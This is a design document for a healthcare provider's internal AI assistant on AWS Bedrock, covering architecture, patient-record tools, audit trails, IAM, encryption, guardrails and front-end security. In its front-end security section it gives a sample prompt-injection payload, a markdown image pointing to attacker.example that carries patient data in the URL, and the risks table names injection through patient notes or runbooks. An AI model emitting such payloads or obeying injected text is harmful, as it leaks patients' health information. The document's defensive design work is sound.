# System Design: Internal AI Assistant for a Healthcare Provider

|              |                                  |
| ------------ | -------------------------------- |
| Status       | v0.2 (draft for MVP)             |
| Owner        | simonangel-fong                  |
| Last updated | 2026-12-18                       |
| Requirements | [PRD v1.0](prd.md)               |
| Security     | [Threat Model](threat-model.md), [PIA](privacy-impact-assessment.md) |

---

## 1. Purpose and scope

This document describes how the MVP defined in the PRD is built: architecture, components, data, security and deployment. Requirement IDs (FR-x, AC-x) refer to the PRD. Decisions marked **ADR** are recorded separately in `docs/adr/`.

## 2. Design principles

1. **Compliance first.** Residency, auditability and least privilege take precedence over convenience, cost and model quality.
2. **Fail closed.** If authorization, audit logging or a residency check fails, the request fails.
3. **The model is untrusted.** Identity, authorization and data scope never come from model output.
4. **Configuration as code.** Models, prompts, guardrails, RAG settings, pricing and thresholds are versioned in git and deployed by CI/CD.
5. **Serverless and destroyable.** Pay-per-use services. Non-production environments are fully torn down with `terraform destroy`.

## 3. Architecture overview

```mermaid
flowchart LR
  subgraph Client
    B[Browser]
  end
  subgraph Edge
    CF[CloudFront]
  end
  subgraph Identity
    COG[Cognito user pool<br/>MFA, groups]
  end
  subgraph API["API Gateway (REST, Cognito authorizer)"]
    APIGW[REST API]
  end
  subgraph VPC["VPC (private subnets, no NAT)"]
    CHAT[Lambda: chat]
    SESS[Lambda: sessions]
    AUD[Lambda: audit]
    FIN[Lambda: finance]
  end
  subgraph Outside VPC["Outside VPC (no PHI)"]
    ADM[Lambda: admin]
    RPT[Lambda: monthly report]
    AGG[Lambda: usage aggregator]
  end
  subgraph Bedrock["Amazon Bedrock (Canada-only routes)"]
    LLM[Converse + Guardrail]
    KB[Knowledge Base: runbooks]
  end
  subgraph Data
    DDB[(DynamoDB)]
    S3P[(S3 app bucket<br/>web/ runbooks/ reports/ athena-results/)]
    FH[Firehose] --> S3A[(S3 audit bucket, Object Lock<br/>audit/ invocation-logs/ evidence/)]
  end

  B --> CF
  B --> COG
  B --> APIGW
  APIGW --> CHAT & SESS & AUD & FIN & ADM
  CHAT --> LLM
  CHAT --> KB
  CHAT --> DDB
  CHAT --> FH
  SESS --> DDB
  CF -- web/ --> S3P
  KB -- runbooks/ --> S3P
  AUD --> S3A
  AUD -- athena-results/ --> S3P
  FIN --> DDB
  FIN -- reports/ --> S3P
  DDB -- stream --> AGG --> DDB
  RPT --> S3P & S3A
  ADM --> COG
```

All resources are in **`ca-central-1`**. Model inference runs only in `ca-central-1` and `ca-west-1`.

## 4. Components

| Component            | Service                                  | Responsibility                                                                        | PRD           |
| -------------------- | ---------------------------------------- | ------------------------------------------------------------------------------------- | ------------- |
| Web UI               | S3 app bucket `web/` + CloudFront (OAC)  | Static single-page app: chat, session list, finance dashboard, audit search, admin    | D8            |
| Identity             | Cognito user pool                        | Sign-in, mandatory TOTP MFA, groups as roles, admin-only account creation             | FR-1          |
| API                  | API Gateway REST (regional)              | Cognito authorizer on all routes, request validation, throttling, access logs         | FR-1, FR-3    |
| Chat service         | Lambda (Python, in VPC)                  | Authorization, profile loading, token caps, Converse calls, tool loop, history, usage | FR-2 – FR-8   |
| Patient tools        | Module inside the chat service           | Read-only single-patient queries, audit write, anomaly check                          | FR-6, FR-10   |
| Knowledge base       | Bedrock Knowledge Base                   | Runbook retrieval with citations                                                      | FR-5          |
| Guardrails           | Bedrock Guardrails (2 configurations)    | PHI masking (non-clinical), content and prompt-attack filters, denied topics          | FR-7          |
| Session service      | Lambda (in VPC)                          | Create, list, rename, delete sessions                                                 | FR-4          |
| Finance service      | Lambda (in VPC)                          | Aggregated cost API, report download links                                            | FR-8          |
| Usage aggregator     | Lambda (DynamoDB Streams)                | Maintains per-day/role/model cost aggregates                                          | FR-8          |
| Monthly report       | EventBridge Scheduler + Lambda           | Builds the PDF from aggregates and Cost Explorer, archives a copy as evidence          | FR-8, AC-F3   |
| Audit service        | Lambda (in VPC) + Athena                 | PHI access search and export, release and evaluation evidence browsing                | FR-9, AC-A1   |
| Admin service        | Lambda                                   | User and group management through the Cognito admin API                               | FR-1          |
| Anomaly detection    | Inline in patient tools + SNS            | Distinct-access counters, threshold checks, hard-limit block, alerts                  | FR-10         |
| Evaluation harness   | Python (CLI / manual GitHub workflow)    | Model evaluation runs, scorecards, evidence upload                                    | FR-13         |
| CI/CD                | GitHub Actions + Terraform               | Plan/apply, residency check, KB sync, release manifest                                | FR-12         |

### 4.1 Assistant profiles

A profile is a YAML file in `app/`, stored next to its prompts and bundled into the chat Lambda package so it's versioned with each release (**ADR**).

```yaml
# clinical profile
id: clinical
allowed_groups: [clinician]
model_id: ca.anthropic.claude-sonnet-5-5   # set by the model-selection ADR
inference: { temperature: 0.2, max_tokens: 1500 }
prompt: prompts/clinical/v1.md
guardrail: { id: ${GUARDRAIL_CLINICAL_ID}, version: "1" }
knowledge_bases: []
tools: [find_patient, get_patient_summary, get_encounters, get_medications, get_allergies, get_observations]
max_tool_rounds: 3
daily_token_cap: 200000
```

The model ID shown is a placeholder until the evaluation decides it.

### 4.2 Patient tools

| Tool                                           | DynamoDB access                                     | Data category      |
| ---------------------------------------------- | --------------------------------------------------- | ------------------ |
| `find_patient(name, date_of_birth)`            | Query GSI `name_dob`                                | identifiers        |
| `get_patient_summary(patient_id)`              | GetItem `patients`                                  | demographics       |
| `get_encounters(patient_id, from, to)`         | Query `patient_records`, SK begins with `ENC#`      | encounters         |
| `get_medications(patient_id, active_only)`     | Query `patient_records`, SK begins with `MED#`      | medications        |
| `get_allergies(patient_id)`                    | Query `patient_records`, SK begins with `ALG#`      | allergies          |
| `get_observations(patient_id, code, from, to)` | Query `patient_records`, SK begins with `OBS#<code>` | observations      |

Execution rules:

1. The caller's identity and group come from the authorizer context, never from tool arguments.
2. Arguments are validated against a JSON schema. `patient_id` must match the ID format. Wildcards and empty filters are rejected.
3. Result size is capped (e.g. 50 records), so a tool can never return a bulk dump.
4. **The audit record is written before the data is returned.** If the audit write fails, the tool returns an error (fail closed).
5. The anomaly counters are updated. If the hard limit is exceeded, the tool refuses and the user is flagged for admin review.

## 5. Key flows

### 5.1 Clinical chat request

```mermaid
sequenceDiagram
  participant U as Clinician (browser)
  participant G as API Gateway
  participant C as Chat Lambda
  participant D as DynamoDB
  participant B as Bedrock (Converse + Guardrail)
  participant F as Firehose → S3 audit

  U->>G: POST /chat {session_id, message} + JWT
  G->>G: Cognito authorizer (token, group)
  G->>C: request + claims
  C->>C: load profile for group, check role
  C->>D: check and reserve daily token cap
  C->>D: load recent history (token budget)
  C->>B: Converse(messages, tools, guardrail)
  B-->>C: toolUse: get_medications(P-10023)
  C->>D: query patient_records
  C->>F: PHI access record (fail closed)
  C->>D: update anomaly counters
  C->>B: Converse(toolResult)
  B-->>C: final answer + usage
  C->>D: save messages, record usage
  C-->>U: 200 {answer, citations, disclaimer}
```

Budgets: Lambda timeout 28 s (under the API Gateway 29 s default), at most 3 tool rounds, and a per-profile `max_tokens`. On timeout, the client gets a retryable error and the partial usage is still recorded.

### 5.2 DevOps chat request

Same as 5.1, but without tools. The chat Lambda calls `Retrieve` on the runbook knowledge base, adds the retrieved chunks and their sources to the prompt, and calls Converse with the non-clinical guardrail. Citations are returned from the retrieval metadata. If retrieval returns nothing above the relevance threshold, the prompt tells the model to label the answer "Not from internal runbooks".

### 5.3 Cost reporting

1. The chat service writes a `usage` item per request (tokens, model, role, estimated cost from the pricing table bundled with the Lambda code).
2. DynamoDB Streams triggers the aggregator, which increments `usage_agg` counters (`date#role#model`). The finance dashboard reads these, so data is seconds to minutes old (AC-F1).
3. On the 1st of each month at 06:00 `America/Toronto`, EventBridge Scheduler runs the report Lambda. It reads the month's aggregates and Bedrock cost from Cost Explorer, renders the PDF, writes it to `s3://<project>-app/reports/YYYY-MM/`, writes a copy to `s3://<project>-audit/evidence/finance-reports/YYYY-MM/`, and records the SHA-256 hash in the evidence object's metadata.

### 5.4 Audit search

The audit API runs **parameterized** Athena queries (no string-built SQL) over `<project>-audit/audit/`, partitioned by `dt=YYYY-MM-DD`. Query results land in `<project>-app/athena-results/`, encrypted with `kms-phi` (set in the Athena workgroup) and expired after 1 day, because they contain PHI. Each search is itself written to the audit stream (AC-A5).

### 5.5 Deployment and release evidence

```mermaid
flowchart LR
  PR[Pull request] --> CHK[fmt, validate, lint, unit tests,<br/>checkov, ADR-link check,<br/>runbook PHI scan]
  CHK --> PLAN[terraform plan]
  PLAN --> MERGE[Merge to master]
  MERGE --> RES[Residency check]
  RES --> APPLY[terraform apply]
  APPLY --> KBS[Runbook sync + KB ingestion]
  KBS --> MAN[Write release manifest → audit bucket evidence/]
```

The **runbook PHI scan** checks every file under `sample-data/runbooks/` for PHI patterns (Ontario health card numbers, dates of birth next to names, phone numbers, email addresses, postal codes). Any match fails the PR, so PHI never reaches the knowledge base (threat T-27). False positives are cleared with an inline allow marker that a reviewer must approve.

The **residency check** resolves every configured model ID. For inference profiles it calls `GetInferenceProfile` and fails if any destination region is outside Canada, or if any model ARN has no region (global routing). For foundation models it checks that the model is invoked in `ca-central-1`.

The **release manifest** is a JSON file written to `<project>-audit/evidence/releases/<timestamp>-<sha>.json`:

```json
{
  "release": "2026-12-20T15:04:05Z",
  "git_sha": "abc1234",
  "deployed_by": "github-actions",
  "profiles": {
    "devops":   { "model": "...", "prompt": "prompts/devops/v1.md", "guardrail": "gr-xxx:1", "kb": "kb-xxx" },
    "clinical": { "model": "...", "prompt": "prompts/clinical/v1.md", "guardrail": "gr-yyy:1" }
  },
  "kb_config": { "embedding_model": "...", "chunking": "...", "source_version": "abc1234" },
  "adrs": ["ADR-001", "ADR-002"],
  "evaluation": "evaluations/2026-12-19/scorecard.md"
}
```

## 6. API design

All routes require a Cognito JWT. Groups are checked in the Lambda as well as the authorizer.

| Method | Path                               | Groups                  | Purpose                                  |
| ------ | ---------------------------------- | ----------------------- | ---------------------------------------- |
| POST   | `/chat`                            | devops, clinician       | Send a message, receive the answer       |
| GET    | `/sessions`                        | devops, clinician       | List own sessions                        |
| POST   | `/sessions`                        | devops, clinician       | Create a session                         |
| GET    | `/sessions/{id}/messages`          | devops, clinician       | Get session history (owner only)         |
| PATCH  | `/sessions/{id}`                   | devops, clinician       | Rename                                   |
| DELETE | `/sessions/{id}`                   | devops, clinician       | Delete (history only, audit retained)    |
| GET    | `/usage/me`                        | devops, clinician       | Remaining daily tokens                   |
| GET    | `/finance/summary?from&to&group_by` | finance, auditor, admin | Aggregated cost                          |
| GET    | `/finance/reports`                 | finance, auditor, admin | List monthly reports (presigned links)   |
| GET    | `/audit/phi-access?patient&user&from&to` | auditor           | Search PHI access                        |
| GET    | `/audit/phi-access/export`         | auditor                 | CSV export                               |
| GET    | `/audit/releases?at=<timestamp>`   | auditor, admin          | Release manifest live at a time          |
| GET    | `/audit/evaluations`               | auditor, admin          | Evaluation evidence                      |
| GET/POST/PATCH | `/admin/users`             | admin                   | Create users, assign groups, unblock     |

Error model: `401` unauthenticated, `403` wrong role (logged), `422` invalid input, `429` token cap or throttling (includes `reset_at`), `504` model timeout (retryable). A full OpenAPI spec is produced during development.

## 7. Data design

### 7.1 Data classification

| Class         | Examples                                                            | Rules                                                         |
| ------------- | ------------------------------------------------------------------- | ------------------------------------------------------------- |
| **PHI**       | Patient records, clinician chat messages, invocation logs, audit records, Athena results | Customer-managed KMS key, VPC-only access, auditor or owner access only |
| **Internal**  | Runbooks, usage metrics, cost data, release manifests, evaluation results | Encrypted, role-restricted                                |
| **Public**    | Web UI assets                                                       | Served through CloudFront only                                |

### 7.2 DynamoDB tables

| Table             | PK / SK                                  | Attributes and notes                                           | TTL    |
| ----------------- | ---------------------------------------- | -------------------------------------------------------------- | ------ |
| `patients`        | `patient_id`                             | Demographics. GSI `name_dob` (`last_name#first_name`, `dob`)   | –      |
| `patient_records` | `patient_id` / `ENC#date#id`, `MED#…`, `ALG#…`, `OBS#code#date` | Encounters, medications, allergies, observations | –      |
| `chat_sessions`   | `user_id` / `session_id`                 | Title, profile, created/updated                                | 90 d   |
| `chat_messages`   | `session_id` / `ts`                      | Role, content (PHI possible), citations, request ID            | 90 d   |
| `usage`           | `user_id#date` / `request_id`            | Model, profile, input/output tokens, estimated cost. Stream enabled | 400 d |
| `usage_daily`     | `user_id` / `date`                       | Atomic token counter for caps                                  | 2 d    |
| `usage_agg`       | `date` / `role#model`                    | Aggregated tokens, requests, cost                              | –      |
| `access_counters` | `user#hour`, `user#day`, `patient#day`   | String sets of patient or clinician IDs for anomaly detection  | 2 d    |
| `user_flags`      | `user_id`                                | Blocked status, reason, reviewed by                            | –      |

All tables use on-demand capacity, point-in-time recovery, and KMS encryption. PHI tables use the PHI key.

### 7.3 S3 buckets

Two buckets, split by one rule: **immutable records go in the audit bucket, everything else goes in the app bucket** (**ADR**). Object Lock and default encryption apply to a whole bucket, so this split keeps web assets and short-lived files out of 7-year retention.

**`<project>-app`**: versioning on, default key `kms-internal`, all public access blocked.

| Folder            | Content                    | Access                                  | Lifecycle / notes                                      |
| ----------------- | -------------------------- | --------------------------------------- | ------------------------------------------------------ |
| `web/`            | UI assets                  | CloudFront OAC, `web/*` only            | Noncurrent versions expire at 30 d                     |
| `runbooks/`       | KB source documents        | CI write. KB service role read          | KB data source limited to this folder                  |
| `reports/`        | Monthly PDF reports        | Finance/auditor read (presigned links)  | –                                                      |
| `athena-results/` | Audit query output (PHI)   | Audit Lambda only                       | Written with `kms-phi` (Athena workgroup). Expires at 1 d |

**`<project>-audit`**: Object Lock with default retention, versioning on, default key `kms-phi`, auditor read-only, deletes denied for all principals.

| Folder                       | Content                                                        | Writer                   |
| ---------------------------- | -------------------------------------------------------------- | ------------------------ |
| `audit/`                     | PHI access, denied access, guardrail, anomaly, auditor-query events | Firehose             |
| `invocation-logs/`           | Bedrock model invocation logs                                  | Bedrock logging          |
| `evidence/releases/`         | Release manifests                                              | CI deploy role           |
| `evidence/evaluations/`      | Evaluation results and scorecards                              | Evaluation role          |
| `evidence/finance-reports/`  | Archived monthly PDF copies with SHA-256 hash                  | Report Lambda            |

Lifecycle (audit bucket): Glacier Deep Archive at 90 d, expire after the retention period. Object Lock mode and retention are Terraform variables: compliance mode for 7 years in `prod`, governance mode for 1 day in `dev` and `demo` (**ADR**).

### 7.4 Audit record schema

```json
{
  "event_id": "uuid", "ts": "2026-12-18T14:03:22Z", "event_type": "phi_access",
  "user_id": "cognito-sub", "group": "clinician", "session_id": "…", "request_id": "…",
  "patient_id": "P-10023", "tool": "get_medications", "categories": ["medications"],
  "record_count": 4, "outcome": "allowed", "source_ip": "…", "release": "abc1234"
}
```

Other event types: `access_denied`, `guardrail_intervention`, `anomaly_alert`, `user_blocked`, `auditor_query`, `group_changed`, `user_created`, `user_disabled`.

## 8. Security design

### 8.1 Identity and authorization

- Cognito: TOTP MFA required, admin-created users only, strong password policy, 15-minute access tokens, 8-hour refresh limit.
- Authorization happens at two layers: the API Gateway authorizer validates the token, and each Lambda checks the group against the route and the profile.
- The user ID for data access comes from the token `sub` claim only. Users can only access their own session IDs.
- **Token storage (T-02):** the web UI keeps access and ID tokens **in memory only**, never in `localStorage` or `sessionStorage`. A page reload signs in again silently through the Cognito refresh flow, or prompts the user. The strict CSP (§8.6) limits what injected script could do.

**Privileged change monitoring (T-04)**

An admin could add their own account to `clinician` or `auditor` and gain PHI access. This is detected and alerted, not just logged:

| Change path                     | Detection                                                                                     |
| ------------------------------- | --------------------------------------------------------------------------------------------- |
| Through the admin API           | The admin Lambda writes a `group_changed` audit event (actor, target user, group, before/after) before calling Cognito. If the audit write fails, the change is refused |
| Outside the app (console, CLI)  | An EventBridge rule on CloudTrail events for `AdminAddUserToGroup`, `AdminRemoveUserFromGroup`, `AdminCreateUser` and `AdminDisableUser` sends them to SNS and the audit stream |

Alerts go to the privacy officer for **any** change to `clinician` or `auditor` membership, and are raised as **critical** when the actor and the target are the same person. The admin API also refuses self-assignment to `clinician` or `auditor`. Group membership is reviewed quarterly (PIA R5).

### 8.2 IAM (least privilege)

| Role                  | Allowed                                                                                     |
| --------------------- | ------------------------------------------------------------------------------------------- |
| Chat Lambda           | `bedrock:Converse` / `InvokeModel` on the selected profile and model ARNs in `ca-central-1` and `ca-west-1` only. `bedrock:Retrieve` on the runbook KB. `ApplyGuardrail` on the two guardrails. Read on patient tables. Read/write on chat, usage and counter tables. Firehose PutRecord |
| Session Lambda        | Chat tables only                                                                            |
| Finance Lambda        | `usage_agg` read. Read/presign on `app/reports/*`                                           |
| Audit Lambda          | Athena on the audit database. Read on `audit/*` and `audit/evidence/*` (audit bucket). Read/write on `app/athena-results/*` |
| Report Lambda         | `ce:GetCostAndUsage`. `usage_agg` read. Write on `app/reports/*` and `audit/evidence/finance-reports/*` |
| Admin Lambda          | Cognito admin actions on the user pool only. Write on `user_flags`. Firehose PutRecord (audit events) |
| CI deploy role (OIDC) | Terraform-managed resources in `dev`/`demo`, within the project's name prefix and IAM path. Assumable only from jobs in this repository's `dev`/`demo` GitHub environments, which allow `master` only. Can't change CI roles, the OIDC provider or `global` state |
| CI plan role (OIDC)   | Read-only: environment state and resource configuration, for `terraform plan` on pull requests. No state writes, no data reads |
| Evaluation role       | Invoke all candidate models, including US-region reference models. Never attached to application workloads |

Explicit denies on all application roles: `bedrock:*` outside `ca-central-1` and `ca-west-1`, and deleting the audit bucket or its objects. Access to each bucket is scoped by folder (`bucket/prefix/*`) in both IAM policies and the bucket policy.

### 8.3 Network

- PHI-handling Lambdas (chat, sessions, audit, finance) run in private subnets in two AZs with **no NAT gateway or internet gateway route**.
- VPC endpoints: Gateway endpoints for DynamoDB and S3. Interface endpoints for Bedrock runtime, Bedrock agent runtime, Firehose, CloudWatch Logs, Athena, KMS and SNS.
- Lambdas that don't handle PHI and need public AWS APIs (report → Cost Explorer, admin → Cognito admin API) run outside the VPC.
- CloudFront enforces HTTPS with security headers (CSP, HSTS). AWS WAF on CloudFront and API Gateway is optional for the MVP.

### 8.4 Encryption

| Key            | Used for                                                                     |
| -------------- | ---------------------------------------------------------------------------- |
| `kms-phi`      | Patient tables, chat tables, audit bucket (default), `app/athena-results/`, Firehose |
| `kms-internal` | Usage tables, app bucket (default: `web/`, `runbooks/`, `reports/`), CloudWatch Logs |

CloudFront (OAC) is granted decrypt on `kms-internal` only. It never has access to `kms-phi`.

Key rotation is enabled. Key policies grant decrypt only to the roles listed in 8.2.

### 8.5 Guardrail configurations

| Policy                   | Non-clinical (DevOps)                         | Clinical                                     |
| ------------------------ | --------------------------------------------- | -------------------------------------------- |
| Sensitive information    | Mask or block names, health card numbers, DOB, addresses, phone, email | Not applied (PHI required)  |
| Content filters          | High                                          | High                                         |
| Prompt attack            | High                                          | High                                         |
| Denied topics            | –                                             | Definitive diagnosis, prescribing instructions |
| Contextual grounding     | Optional (if available in region)             | Optional (if available in region)            |

### 8.6 Front-end security

Model output is untrusted content. If the UI rendered it as HTML or loaded images from it, a prompt injection could make the **browser** send PHI to an outside URL (for example `![x](https://attacker.example/?d=<PHI>)`). No internet egress from Lambda doesn't stop this, because the browser makes the request (T-24).

| Control                 | Design                                                                                                  |
| ----------------------- | ------------------------------------------------------------------------------------------------------- |
| Output rendering        | Model output is rendered as plain text plus a safe markdown subset (paragraphs, lists, bold, code). Raw HTML is escaped. Images aren't rendered. Links are shown as plain text, never auto-loaded or previewed |
| Sanitization            | A markdown renderer with HTML disabled, followed by a DOM sanitizer (e.g. DOMPurify) with an allowlist of tags |
| Content Security Policy | `default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self'; connect-src 'self' https://<api-domain> https://cognito-idp.ca-central-1.amazonaws.com https://<cognito-domain>; frame-ancestors 'none'; base-uri 'self'; form-action 'self'` |
| Other headers           | HSTS, `X-Content-Type-Options: nosniff`, `Referrer-Policy: no-referrer`, set by a CloudFront response headers policy |
| API caching             | All API responses return `Cache-Control: no-store`, so PHI isn't cached by the browser or any intermediary (T-10) |
| Dependencies            | Front-end packages pinned and scanned (Dependabot). No third-party scripts, analytics or CDNs at runtime |

## 9. Model evaluation harness

| Item        | Design                                                                                              |
| ----------- | --------------------------------------------------------------------------------------------------- |
| Location    | `evaluation/` in the repo. Run locally or from a manual GitHub workflow with the evaluation role          |
| Datasets    | `evaluation/model/`: DevOps, clinical and safety test sets (prompts, expected facts, expected tool calls, rubric). `evaluation/rag/`: retrieval test set for the knowledge base |
| Runner      | Converse API for every candidate. Same prompts, tools, temperature. 3 runs per prompt               |
| Scoring     | Code checks (tool name/arguments, citation presence, disclaimer, injection outcome) plus an LLM judge on a Canada-only route for correctness and faithfulness. About 10% human review |
| Outputs     | `results.jsonl`, `scorecard.md`, `scorecard.csv`, uploaded to `<project>-audit/evidence/evaluations/<date>/`       |
| Reference runs | Ineligible models run in US regions on synthetic data only, using the evaluation role           |

## 10. Observability

| Signal   | Implementation                                                                                         |
| -------- | ------------------------------------------------------------------------------------------------------ |
| Logs     | Structured JSON (request ID, user ID, profile, latency, token counts, outcome). **Never prompt or answer text** |
| Metrics  | Custom metrics: latency, tool rounds, guardrail interventions, cap rejections, audit write failures, timeouts. Bedrock runtime metrics |
| Dashboard | Operations dashboard (admin/DevOps). No PHI                                                          |
| Alarms   | 5xx rate, Bedrock throttling, timeouts, audit write failures (critical), anomaly alerts, privileged group changes (critical on self-assignment), budget thresholds |
| Tracing  | X-Ray on API Gateway and Lambda (metadata only)                                                        |

## 11. Repository layout

```
.
├── app/                 # application source code, including assistant profiles and prompts (§4.1)
├── sample-data/         # synthetic sample data, never real PHI
│   ├── runbooks/        # knowledge base source documents (§5.5)
│   └── patients/        # synthetic patient records (§7.2)
├── evaluation/          # evaluation harness and datasets (§9)
│   ├── model/           # model evaluation
│   └── rag/             # retrieval (RAG) evaluation
├── web/                 # static UI
├── tests/               # automated tests: unit, acceptance criteria, security tests
├── terraform/           # infrastructure: reusable modules and environment roots (§12)
├── .github/             # GitHub Actions workflows and their check scripts, CODEOWNERS
└── docs/                # PRD, design documents, ADRs
```

## 12. Environments

| Environment | Purpose                    | Notes                                                                    |
| ----------- | -------------------------- | ------------------------------------------------------------------------ |
| `global`    | Cross-environment resources | This repository's CI roles. Applied locally by an admin, never by CI. State in the central state bucket |
| `dev`       | Daily development and testing | Deployed by CI on merge to `master`. Governance-mode Object Lock (1 day). Synthetic data. Fully destroyable |
| `demo`      | Presenting                 | Deployed by CI on manual dispatch. Same settings as `dev`. Fully destroyable |
| `prod`      | Reference configuration    | Same modules. Compliance-mode Object Lock (7 years). Not deployed in the MVP |

## 13. Capacity, limits and cost drivers

| Item                         | Design value / note                                                                  |
| ---------------------------- | ------------------------------------------------------------------------------------ |
| Peak load                    | ~20 concurrent chats, low single-digit requests per second                           |
| Request latency budget       | 28 s Lambda timeout, p95 target ≤ 20 s                                               |
| Bedrock quotas               | Verify tokens-per-minute quotas for the selected Canada profiles. Request increases before go-live |
| Lambda concurrency           | Reserved concurrency on the chat Lambda to protect Bedrock quotas and cost           |
| Main fixed cost              | Interface VPC endpoints (~7 endpoints × 2 AZs, billed hourly). The largest idle cost in `dev` and `demo` |
| Main variable cost           | Bedrock tokens. Capped per user per day                                              |

## 14. Implementation checks

Each check runs in the phase that first needs it (Development Plan §5) and is recorded as an ADR where a decision follows:

| Check                                                                          | Fallback                                                  |
| ------------------------------------------------------------------------------ | --------------------------------------------------------- |
| Firehose delivery into an Object Lock bucket                                   | Chat Lambda writes audit objects directly with S3 PutObject |
| VPC interface endpoint availability in `ca-central-1` for each service listed  | Move the affected non-PHI function outside the VPC        |
| API Gateway integration timeout above 29 s                                     | Keep the 28 s budget. Bring streaming forward if p95 doesn't fit |
| Guardrail contextual grounding in `ca-central-1`                               | Rely on the faithfulness checks in the evaluation         |
| Model access enablement for each candidate                                     | Drop candidates that can't be enabled, and record why     |
| Bedrock invocation logging scope (region-wide, includes evaluation runs)       | Accept it and document; evaluation uses synthetic data only |

## 15. ADR backlog

| ADR     | Topic                                                                    |
| ------- | ------------------------------------------------------------------------ |
| ADR-001 | Model selection criteria (committed before evaluation)                   |
| ADR-002 | Model selection results and decision                                     |
| ADR-003 | Data residency and Canada-only inference routing                         |
| ADR-004 | Synchronous chat for MVP, streaming in v1.1                              |
| ADR-005 | No internet egress (no web search, no NAT)                               |
| ADR-006 | RAG configuration: vector store, embedding model, chunking, reranking    |
| ADR-007 | Guardrail policies per profile                                           |
| ADR-008 | Audit storage: two-bucket layout, Object Lock mode per environment, 7-year retention |
| ADR-009 | Profiles and prompts bundled with the Lambda package                     |
| ADR-010 | Anomaly detection thresholds                                             |
| ADR-011 | Front-end output rendering and token storage                             |

## 16. Risks

| Risk                                                             | Impact                         | Mitigation                                                       |
| ---------------------------------------------------------------- | ------------------------------ | ---------------------------------------------------------------- |
| Limited model choice on Canada routes; future models may not arrive | Lower quality, migration risk | Evidence-based selection; re-evaluate when AWS adds models       |
| Synchronous chat exceeds the API timeout with multiple tool calls | Failed requests               | Tool and token caps; latency gate in evaluation; streaming in v1.1 |
| Audit write failure blocks clinicians                            | Availability                   | Fail closed by design; critical alarm; retry with backoff        |
| Prompt injection via patient notes or runbooks                   | Data leakage                   | Single-patient tools, server-side scope, guardrails, adversarial tests |
| VPC endpoint cost in an idle environment                         | Cost                           | Tear down `dev` and `demo` when not in use                       |
| Compliance-mode Object Lock applied by mistake in `dev`/`demo`   | Bucket undeletable for 7 years | Mode is a per-environment variable; CI check blocks compliance mode outside `prod` |
